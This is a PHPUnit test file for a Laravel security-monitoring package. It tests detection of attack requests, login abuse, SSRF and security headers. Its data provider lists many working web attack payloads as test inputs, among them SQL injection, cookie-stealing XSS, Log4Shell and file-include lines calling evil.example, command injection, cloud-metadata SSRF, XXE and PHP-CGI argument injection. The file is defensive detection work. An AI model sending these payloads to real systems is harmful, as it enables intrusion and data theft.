<?php

namespace Phpguard\Laracheck\Tests;

use Illuminate\Auth\Events\Failed;
use Illuminate\Auth\Events\Lockout;
use Illuminate\Auth\Events\Login;
use Illuminate\Auth\Events\PasswordResetLinkSent;
use Illuminate\Auth\Events\Registered;
use Illuminate\Foundation\Auth\User;
use Illuminate\Http\Request;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Route;
use Illuminate\Support\Str;
use Phpguard\Laracheck\Facades\Laracheck;
use Phpguard\Laracheck\Security\ConfigChecks;
use Phpguard\Laracheck\Security\Hosts;
use Phpguard\Laracheck\Security\Signatures;
use Phpguard\Laracheck\Security\ThreatReport;
use Phpguard\Laracheck\Support\Db;
use Phpguard\Laracheck\Support\Period;
use Phpguard\Laracheck\Tests\Support\Payloads;
use PHPUnit\Framework\Attributes\DataProvider;

class SecurityTest extends TestCase
{
    public static function attacks(): array
    {
        return [
            'union select' => ['/products?id=1 UNION ALL SELECT username,password FROM users', 'sqli'],
            'or 1=1' => ["/login?user=admin' OR '1'='1", 'sqli'],
            'encoded sleep' => ['/search?q=1%27%20AND%20SLEEP(5)--', 'sqli'],
            'information schema' => ['/x?q=select table_name from information_schema.tables', 'sqli'],
            'script tag' => ['/search?q=<script>alert(1)</script>', 'xss'],
            'event handler' => ['/search?q=%3Cimg%20src=x%20onerror=alert(document.cookie)%3E', 'xss'],
            'javascript url' => ['/redirect?to=javascript:alert(1)', 'xss'],
            'traversal' => ['/download?file=../../../../etc/passwd', 'path_traversal'],
            'double encoded traversal' => ['/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd', 'path_traversal'],
            'log4shell' => ['/?x=${jndi:ldap://evil.example/a}', 'rce'],
            'php wrapper' => ['/page?file=php://filter/convert.base64-encode/resource=index', 'rce'],
            'shell' => ['/ping?host=127.0.0.1;cat /etc/hosts', 'rce'],
            'metadata ssrf' => ['/fetch?url=http://169.254.169.254/latest/meta-data/', 'ssrf'],
            'gopher ssrf' => ['/fetch?url=gopher://127.0.0.1:6379/_', 'ssrf'],
            'dotenv' => ['/.env', 'sensitive_file'],
            'git' => ['/.git/config', 'sensitive_file'],
            'backup' => ['/backup.sql', 'sensitive_file'],
            'php file' => ['/phpinfo.php', 'sensitive_file'],
            'other php file' => ['/old/login.php', 'sensitive_file'],
            // beyond the top 10
            'ignition' => ['/_ignition/execute-solution', 'cve_exploit'],
            'phpunit' => ['/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', 'cve_exploit'],
            'php-cgi' => ['/index.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input', 'cve_exploit'],
            'ognl' => ['/?x=%24%7B%28%23a%3D%40java.lang.Runtime%40getRuntime%28%29%29%7D', 'cve_exploit'],
            'spring4shell' => ['/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x', 'cve_exploit'],
            'thinkphp' => ['/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array', 'cve_exploit'],
            'apache traversal' => ['/cgi-bin/.%2e/.%2e/.%2e/bin/sh', 'cve_exploit'],
            'webshell' => ['/uploads/wso.php', 'webshell'],
            'webshell in well-known' => ['/.well-known/x.php', 'webshell'],
            'deserialization' => ['/?data=O:8:"stdClass":1:{s:1:"a";i:1;}', 'deserialization'],
            'phar' => ['/?file=phar://uploads/avatar.jpg', 'deserialization'],
            'java serialized' => ['/?state=rO0ABXNyABFqYXZh', 'deserialization'],
            'ssti' => ['/greet?name={{7*7}}', 'ssti'],
            'ssti jinja' => ["/greet?name={{''.__class__.__mro__[1].__subclasses__()}}", 'ssti'],
            'xxe in url' => ['/import?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>', 'xxe'],
            'nosql' => ['/login?username=admin&password[$ne]=x', 'nosqli'],
            'ldap' => ['/people?name=*)(uid=*))(|(uid=*', 'ldap_injection'],
            'rfi' => ['/index?page=http://evil.example/shell.txt?', 'file_inclusion'],
            'crlf' => ['/lang?l=en%0d%0aSet-Cookie:%20admin=1', 'crlf'],
            'mail header' => ['/contact?email=a@b.c%0aBcc:%20victims@example.com', 'crlf'],
            'prototype pollution' => ['/settings?__proto__[admin]=1', 'prototype_pollution'],
            'open redirect' => ['/login?next=//evil.example', 'open_redirect'],
            'open redirect backslash' => ['/login?redirect=/%5Cevil.example', 'open_redirect'],
            'open redirect at' => ['/sso?return_to=https://example.com@evil.example/', 'open_redirect'],
            'null byte' => ['/download?file=report.pdf%00.php', 'null_byte'],
            'botnet' => ['/HNAP1/', 'botnet_probe'],
            'gpon' => ['/GponForm/diag_Form', 'botnet_probe'],
            'actuator' => ['/actuator/env', 'botnet_probe'],
            'wordpress' => ['/wp-login.php', 'cms_probe'],
            'xmlrpc' => ['/xmlrpc.php', 'cms_probe'],
            'joomla' => ['/administrator/index.php', 'cms_probe'],
            'graphql' => ['/graphql?query={__schema{types{name}}}', 'graphql_introspection'],
            'page size' => ['/api-docs/orders?per_page=100000', 'pagination_abuse'],
            'negative limit' => ['/orders?limit=-1', 'pagination_abuse'],
            'session in url' => ['/cart;jsessionid=abc?PHPSESSID=abc123', 'session_in_url'],
            'password in url' => ['/connect?user=bob&password=hunter2', 'credentials_in_url'],
            'api key in url' => ['/report?api_key=sk_live_123', 'credentials_in_url'],
        ];
    }

    #[DataProvider('attacks')]
    public function test_known_attack_payloads_are_recognised(string $uri, string $signature): void
    {
        $this->assertSame($signature, Signatures::match(Request::create($uri)));
    }

    public static function harmless(): array
    {
        return [
            ['/products?page=2&sort=price'],
            ['/blog/european-union-select-committee'],
            ["/search?q=O'Brien"],
            ['/search?q=rock and roll'],
            ['/pets?filter=dog|cat'],
            ['/docs/select-from-a-list'],
            ['/index.php/home'],
            ['/index.php'],
            ['/.well-known/security.txt'],
            ['/users/12/edit?tab=security'],
            ['/callback?redirect=https://example.com/a?b=c'],
            ['/login?next=/dashboard'],
            ['/checkout/success?session_id=cs_test_123'],
            ['/images/photo.jpg?size=1920&w=1080'],
            ['/orders?per_page=50&limit=100'],
            ['/email/verify/1/abc?expires=1700000000&signature=deadbeef'],
            ['/reset-password/abc123?email=jane@example.com'],
            ['/docs/graphql-schema'],
            ['/blog/how-to-use-shell-commands'],
            ['/administration/users'],
        ];
    }

    #[DataProvider('harmless')]
    public function test_ordinary_urls_are_not_flagged(string $uri): void
    {
        $this->assertNull(Signatures::match(Request::create($uri)));
    }

    public function test_scanners_are_recognised_by_user_agent(): void
    {
        $request = Request::create('/', server: ['HTTP_USER_AGENT' => 'sqlmap/1.7.2#stable (https://sqlmap.org)']);
        $this->assertSame('scanner', Signatures::match($request));

        $browser = Request::create('/', server: ['HTTP_USER_AGENT' => 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15']);
        $this->assertNull(Signatures::match($browser));
    }

    public function test_headers_methods_tokens_and_uploads_are_inspected(): void
    {
        $jwt = rtrim(strtr(base64_encode('{"alg":"none","typ":"JWT"}'), '+/', '-_'), '=').'.eyJzdWIiOiIxIn0.';
        $this->assertSame('jwt_none', Signatures::match(Request::create('/api/me', server: ['HTTP_AUTHORIZATION' => 'Bearer '.$jwt])));
        $signed = rtrim(strtr(base64_encode('{"alg":"HS256","typ":"JWT"}'), '+/', '-_'), '=').'.eyJzdWIiOiIxIn0.c2ln';
        $this->assertNull(Signatures::match(Request::create('/api/me', server: ['HTTP_AUTHORIZATION' => 'Bearer '.$signed])));

        $this->assertSame('host_header', Signatures::match(Request::create('/password/reset', server: ['HTTP_X_FORWARDED_HOST' => 'evil.example'])));
        $this->assertSame('host_header', Signatures::match(Request::create('/', server: ['HTTP_X_ORIGINAL_URL' => '/admin'])));
        $this->assertNull(Signatures::match(Request::create('/', server: ['HTTP_X_FORWARDED_HOST' => 'localhost'])));
        config(['laracheck.security.allowed_hosts' => ['shop.example']]);
        $this->assertNull(Signatures::match(Request::create('/', server: ['HTTP_X_FORWARDED_HOST' => 'shop.example'])));

        $this->assertSame('ip_spoofing', Signatures::match(Request::create('/admin', server: ['HTTP_X_FORWARDED_FOR' => '127.0.0.1'])));
        $this->assertSame('ip_spoofing', Signatures::match(Request::create('/admin', server: ['HTTP_X_ORIGINATING_IP' => '127.0.0.1'])));
        $this->assertNull(Signatures::match(Request::create('/', server: ['HTTP_X_FORWARDED_FOR' => '203.0.113.5, 10.0.0.2'])));

        $this->assertSame('method_tampering', Signatures::match(Request::create('/', 'TRACE')));
        $this->assertSame('method_tampering', Signatures::match(Request::create('/', 'POST', server: ['HTTP_X_HTTP_METHOD_OVERRIDE' => 'TRACE'])));
        $this->assertNull(Signatures::match(Request::create('/posts/1', 'POST', ['_method' => 'DELETE'])));

        $upload = Request::create('/avatar', 'POST', files: ['avatar' => UploadedFile::fake()->create('me.php.jpg', 1)]);
        $this->assertSame(['signature' => 'malicious_upload', 'detail' => 'me.php.jpg'], Signatures::inspect($upload));
        $photo = Request::create('/avatar', 'POST', files: ['photos' => [UploadedFile::fake()->create('holiday.jpg', 1)]]);
        $this->assertNull(Signatures::match($photo));

        $xml = Request::create('/import', 'POST', server: ['CONTENT_TYPE' => 'application/xml'],
            content: '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>');
        $this->assertSame('xxe', Signatures::match($xml));
        $graphql = Request::create('/graphql', 'POST', server: ['CONTENT_TYPE' => 'application/json'],
            content: '{"query":"query { __schema { types { name } } }"}');
        $this->assertSame('graphql_introspection', Signatures::match($graphql));
    }

    public function test_scripted_clients_are_flagged_outside_the_api(): void
    {
        $this->assertSame('automation', Signatures::match(Request::create('/products', server: ['HTTP_USER_AGENT' => 'python-requests/2.31.0'])));
        $this->assertSame('automation', Signatures::match(Request::create('/products', server: ['HTTP_USER_AGENT' => ''])));
        $this->assertSame('automation', Signatures::match(Request::create('/', server: ['HTTP_USER_AGENT' => 'Mozilla/5.0 HeadlessChrome/120.0'])));
        $this->assertNull(Signatures::match(Request::create('/api/orders', server: ['HTTP_USER_AGENT' => 'python-requests/2.31.0'])));

        config(['laracheck.security.detect_automation' => false]);
        $this->assertNull(Signatures::match(Request::create('/products', server: ['HTTP_USER_AGENT' => 'curl/8.4.0'])));
    }

    public function test_internal_hosts_are_classified(): void
    {
        $this->assertSame('metadata', Hosts::classify('169.254.169.254'));
        $this->assertSame('metadata', Hosts::classify('metadata.google.internal'));
        $this->assertSame('internal', Hosts::classify('127.0.0.1'));
        $this->assertSame('internal', Hosts::classify('10.0.3.7'));
        $this->assertSame('internal', Hosts::classify('localhost'));
        $this->assertSame('internal', Hosts::classify('[::1]'));
        $this->assertNull(Hosts::classify('api.stripe.com'));
        $this->assertNull(Hosts::classify('8.8.8.8'));

        $this->assertTrue(Hosts::isPayment('api.stripe.com'));
        $this->assertTrue(Hosts::isSms('api.twilio.com'));
        $this->assertFalse(Hosts::isSms('nottwilio.com'));
    }

    public function test_attacks_and_suspicious_statuses_are_recorded_even_when_not_sampled(): void
    {
        $storage = Laracheck::fake();
        config(['laracheck.sample_rate' => 0.0]);
        Route::get('/products', fn () => 'ok');
        Route::get('/secret', fn () => abort(403));

        $this->get('/products?id=1 UNION SELECT password FROM users', ['User-Agent' => 'curl/8.0'])->assertOk();
        $this->get('/products')->assertOk();
        $this->get('/secret')->assertForbidden();
        $this->get('/nope')->assertNotFound();

        $events = $storage->events('security');
        $this->assertCount(3, $events);
        $this->assertSame(['sqli', 200, 'curl/8.0'], [$events[0]['signature'], $events[0]['status'], $events[0]['user_agent']]);
        $this->assertSame([null, 403], [$events[1]['signature'], $events[1]['status']]);
        $this->assertSame([null, 404], [$events[2]['signature'], $events[2]['status']]);
    }

    public function test_ignored_ips_and_the_switch_turn_recording_off(): void
    {
        $storage = Laracheck::fake();

        config(['laracheck.security.ignore_ips' => ['127.0.0.1']]);
        $this->get('/.env')->assertNotFound();
        $this->assertSame([], $storage->events('security'));

        config(['laracheck.security.ignore_ips' => [], 'laracheck.security.enabled' => false]);
        $this->get('/.env')->assertNotFound();
        $this->assertSame([], $storage->events('security'));
    }

    public function test_failed_logins_keep_the_login_but_never_the_password(): void
    {
        $storage = Laracheck::fake();
        Route::post('/login', function () {
            event(new Failed('web', null, ['email' => ' Jane@Example.com ', 'password' => 'hunter2']));
            event(new Lockout(request()));

            return response('no', 422);
        });

        $this->post('/login', ['email' => 'jane@example.com'], ['REMOTE_ADDR' => '203.0.113.9'])->assertStatus(422);

        $events = $storage->events('security');
        $this->assertSame(['login_failed', 'jane@example.com', '203.0.113.9'], [$events[0]['kind'], $events[0]['identifier'], $events[0]['ip']]);
        $this->assertSame('lockout', $events[1]['kind']);
        $this->assertStringNotContainsString('hunter2', json_encode($storage->batches));
    }

    public function test_the_page_lists_findings_and_the_catalog(): void
    {
        $events = [];
        for ($i = 0; $i < 12; $i++) {
            $events[] = self::event(['kind' => 'login_failed', 'ip' => '203.0.113.9', 'identifier' => 'admin@example.com', 'status' => null]);
        }
        for ($i = 0; $i < 6; $i++) {
            $events[] = self::event(['kind' => 'login_failed', 'ip' => '198.51.100.4', 'identifier' => "user{$i}@example.com", 'status' => null]);
        }
        $events[] = self::event(['signature' => 'sqli', 'ip' => '192.0.2.50', 'url' => 'https://shop.test/products?id=1 UNION SELECT 1', 'status' => 500]);
        $events[] = self::event(['signature' => 'sensitive_file', 'ip' => '192.0.2.77', 'url' => 'https://shop.test/.env', 'status' => 200]);
        for ($i = 0; $i < 31; $i++) {
            $events[] = self::event(['ip' => '192.0.2.80', 'url' => "https://shop.test/guess-{$i}", 'status' => 404]);
        }
        $this->store($events);
        $this->store([['type' => 'outgoing_request', 'trace_id' => (string) Str::uuid(), 'timestamp' => microtime(true),
            'method' => 'GET', 'url' => 'http://169.254.169.254/latest/meta-data/iam/', 'status' => 200, 'duration_ms' => 3.0]]);
        $this->store([Payloads::exception(['exception' => ['class' => 'Illuminate\\Database\\QueryException',
            'message' => 'SQLSTATE[42000]: Syntax error or access violation: 1064 You have an error in your SQL syntax']])]);

        $this->assertSame([
            'account_targeted' => ['admin@example.com'],
            'brute_force' => ['203.0.113.9'],
            'credential_stuffing' => ['198.51.100.4'],
            'enumeration' => ['192.0.2.80'],
            'sensitive_file' => ['192.0.2.77'],
            'sql_errors' => ['QueryException'],
            'sqli' => ['192.0.2.50'],
            'ssrf' => ['169.254.169.254'],
        ], self::findings());

        $this->actingAs($this->admin())->get('/laracheck/security')
            ->assertOk()
            ->assertSee('Beta')
            ->assertSee('Password brute force')        // 12 failures from one IP
            ->assertSee('Credential stuffing')         // 6 accounts from one IP
            ->assertSee('Targeted account')            // admin@example.com 12 times
            ->assertSee('SQL injection attempts')
            ->assertSee('check that the file is not public')
            ->assertSee('Forced browsing')
            ->assertSee('Server-side request forgery')
            ->assertSee('cloud metadata endpoint')
            ->assertSee('SQL syntax errors')
            ->assertSee('Not detected')                // e.g. XSS
            ->assertSee('192.0.2.50');

        $this->actingAs($this->admin())->get('/laracheck/security?threat=sqli')
            ->assertOk()->assertSee('· SQL injection attempts')->assertSee('192.0.2.50')->assertSee('Show all');

        $this->actingAs($this->admin())->get('/laracheck/security?ip=192.0.2.80')
            ->assertOk()->assertSee('Activity of 192.0.2.80')->assertSee('guess-30');
    }

    public function test_account_events_are_recorded(): void
    {
        $storage = Laracheck::fake();
        $user = (new User)->forceFill(['id' => 5, 'email' => 'Jane@Example.com']);
        Route::post('/account', function () use ($user) {
            event(new Login('web', $user, false));
            event(new Registered($user));
            event(new PasswordResetLinkSent($user));
            event('Laravel\\Fortify\\Events\\TwoFactorAuthenticationFailed', [(object) ['user' => $user]]);

            return 'ok';
        });

        $this->post('/account', [], ['REMOTE_ADDR' => '203.0.113.9'])->assertOk();

        $events = $storage->events('security');
        $this->assertSame(['login', 'registered', 'reset_requested', 'otp_failed'], array_column($events, 'kind'));
        $this->assertSame(['5', 'jane@example.com', '203.0.113.9'], [$events[0]['user_id'], $events[0]['identifier'], $events[0]['ip']]);
    }

    public function test_account_abuse_payment_sms_mail_and_traffic_findings(): void
    {
        config(['laracheck.security.thresholds.requests_per_minute' => 20, 'laracheck.security.thresholds.distinct_objects' => 15]);
        $at = fn (int $minutesAgo) => now()->subMinutes($minutesAgo)->getTimestamp() + 0.5;

        $events = [];
        foreach (range(1, 6) as $i) {
            $events[] = self::event(['kind' => 'login_failed', 'ip' => '198.51.100.7', 'identifier' => 'ceo@example.com', 'status' => null, 'timestamp' => $at(30)]);
            $events[] = self::event(['kind' => 'otp_failed', 'ip' => '198.51.100.8', 'identifier' => 'cfo@example.com', 'status' => null]);
            $events[] = self::event(['kind' => 'registered', 'ip' => '198.51.100.9', 'identifier' => "bot{$i}@spam.example", 'status' => null]);
            $events[] = self::event(['kind' => 'reset_requested', 'ip' => '198.51.100.10', 'identifier' => 'victim@example.com', 'status' => null]);
        }
        $events[] = self::event(['kind' => 'login', 'ip' => '198.51.100.7', 'identifier' => 'ceo@example.com', 'user_id' => '1', 'status' => null, 'timestamp' => $at(5)]);
        $this->store($events);

        $calls = [];
        foreach (range(1, 12) as $i) {
            $calls[] = ['type' => 'outgoing_request', 'trace_id' => (string) Str::uuid(), 'timestamp' => microtime(true),
                'method' => 'POST', 'url' => 'https://api.stripe.com/v1/payment_intents', 'status' => 402, 'duration_ms' => 80.0];
        }
        foreach (range(1, 60) as $i) {
            $calls[] = ['type' => 'outgoing_request', 'trace_id' => (string) Str::uuid(), 'timestamp' => microtime(true),
                'method' => 'POST', 'url' => 'https://api.twilio.com/2010-04-01/Messages.json', 'status' => 201, 'duration_ms' => 50.0];
        }
        foreach (range(1, 120) as $i) {
            $calls[] = ['type' => 'notification', 'trace_id' => (string) Str::uuid(), 'timestamp' => microtime(true),
                'kind' => 'mail', 'name' => 'App\\Mail\\ContactForm', 'channel' => 'mail'];
        }
        $this->store($calls);

        $requests = [];
        foreach (range(1, 25) as $i) {
            $requests[] = Payloads::request(['ip' => '192.0.2.200', 'route' => 'orders/{order}', 'url' => "https://shop.test/orders/{$i}", 'timestamp' => $at(2)]);
            $requests[] = Payloads::request(['ip' => '192.0.2.201', 'status' => 500, 'url' => 'https://shop.test/search?q=%ff']);
        }
        foreach (range(1, 12) as $i) {
            $requests[] = Payloads::request(['ip' => "203.0.113.{$i}", 'user_id' => '42']);
        }
        $this->store($requests);

        $found = self::findings();
        $this->assertSame([
            'account_sharing' => ['#42'],
            'account_takeover' => ['ceo@example.com'],
            'card_testing' => ['api.stripe.com'],
            'error_fuzzing' => ['192.0.2.201'],
            'id_enumeration' => ['192.0.2.200'],
            'mail_flood' => ['ContactForm'],
            'otp_brute_force' => ['198.51.100.8', 'cfo@example.com'],
            'password_reset_abuse' => ['198.51.100.10', 'victim@example.com'],
            'registration_spam' => ['198.51.100.9'],
            'request_flood' => ['192.0.2.200', '192.0.2.201'],
            'sms_pumping' => ['api.twilio.com'],
        ], $found);

        $this->actingAs($this->admin())->get('/laracheck/security')
            ->assertOk()
            ->assertSee('Logged in from 198.51.100.7 after 6 failed attempts', false)
            ->assertSee('Beyond the OWASP Top 10');
    }

    public function test_security_headers_of_html_pages_are_checked(): void
    {
        ConfigChecks::reset();
        $this->actingAs($this->admin())->get('/laracheck/security')->assertSee('Checked on the next HTML page your app serves.');

        Route::get('/page', fn () => response('<html><body>hi</body></html>')->header('X-Frame-Options', 'DENY'));
        $this->get('/page')->assertOk();

        $this->assertTrue(ConfigChecks::observedHeaders()['frame']);
        $this->assertFalse(ConfigChecks::observedHeaders()['csp']);
        $this->actingAs($this->admin())->get('/laracheck/security')
            ->assertSee('A CSP limits what an injected script can do.')
            ->assertDontSee('No X-Frame-Options or CSP frame-ancestors');
    }

    public function test_an_empty_period_shows_nothing_suspicious(): void
    {
        $this->actingAs($this->admin())->get('/laracheck/security')
            ->assertOk()->assertSee('Nothing suspicious in this period');

        $this->actingAs($this->admin())->get('/laracheck')->assertSee('Suspicious activity');
    }

    public function test_old_security_events_are_pruned(): void
    {
        $this->store([self::event(['timestamp' => now()->subDays(30)->getTimestamp()]), self::event()]);

        $this->artisan('laracheck:prune')->assertSuccessful();

        $this->assertSame(1, Db::table('security_events')->count());
    }

    /** @return array<string, list<string>> threat => subjects, sorted */
    private static function findings(): array
    {
        $found = [];
        foreach ((new ThreatReport(Period::fromKey('24h')))->findings() as $finding) {
            $found[$finding['threat']][] = $finding['subject'];
        }
        ksort($found);

        return array_map(function ($subjects) {
            sort($subjects);

            return $subjects;
        }, $found);
    }

    private static function event(array $overrides = []): array
    {
        return array_merge([
            'type' => 'security',
            'trace_id' => (string) Str::uuid(),
            'timestamp' => microtime(true),
            'kind' => 'request',
            'signature' => null,
            'ip' => '127.0.0.1',
            'method' => 'GET',
            'url' => 'https://shop.test/',
            'status' => 404,
        ], $overrides);
    }
}
